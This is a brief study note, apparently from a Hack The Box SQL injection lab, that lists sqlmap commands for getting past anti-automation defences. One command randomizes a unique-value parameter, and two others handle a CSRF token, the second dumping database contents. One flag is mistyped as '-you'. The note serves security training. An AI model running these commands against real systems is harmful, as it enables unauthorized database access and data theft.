# Unique Value__id Bypass

zahranSatosh@htb[/htb]$ sqlmap -you "http://www.example.com/?id=1&rp=29125" --randomize=rp --batch -v 5 | grep URI

---

```bash
sqlmap -r req.txt -p id --csrf-token="uid"

sqlmap -r req.txt -p id --csrf-token="uid" --dump
```

![[Pasted image 20260403054934.png]]
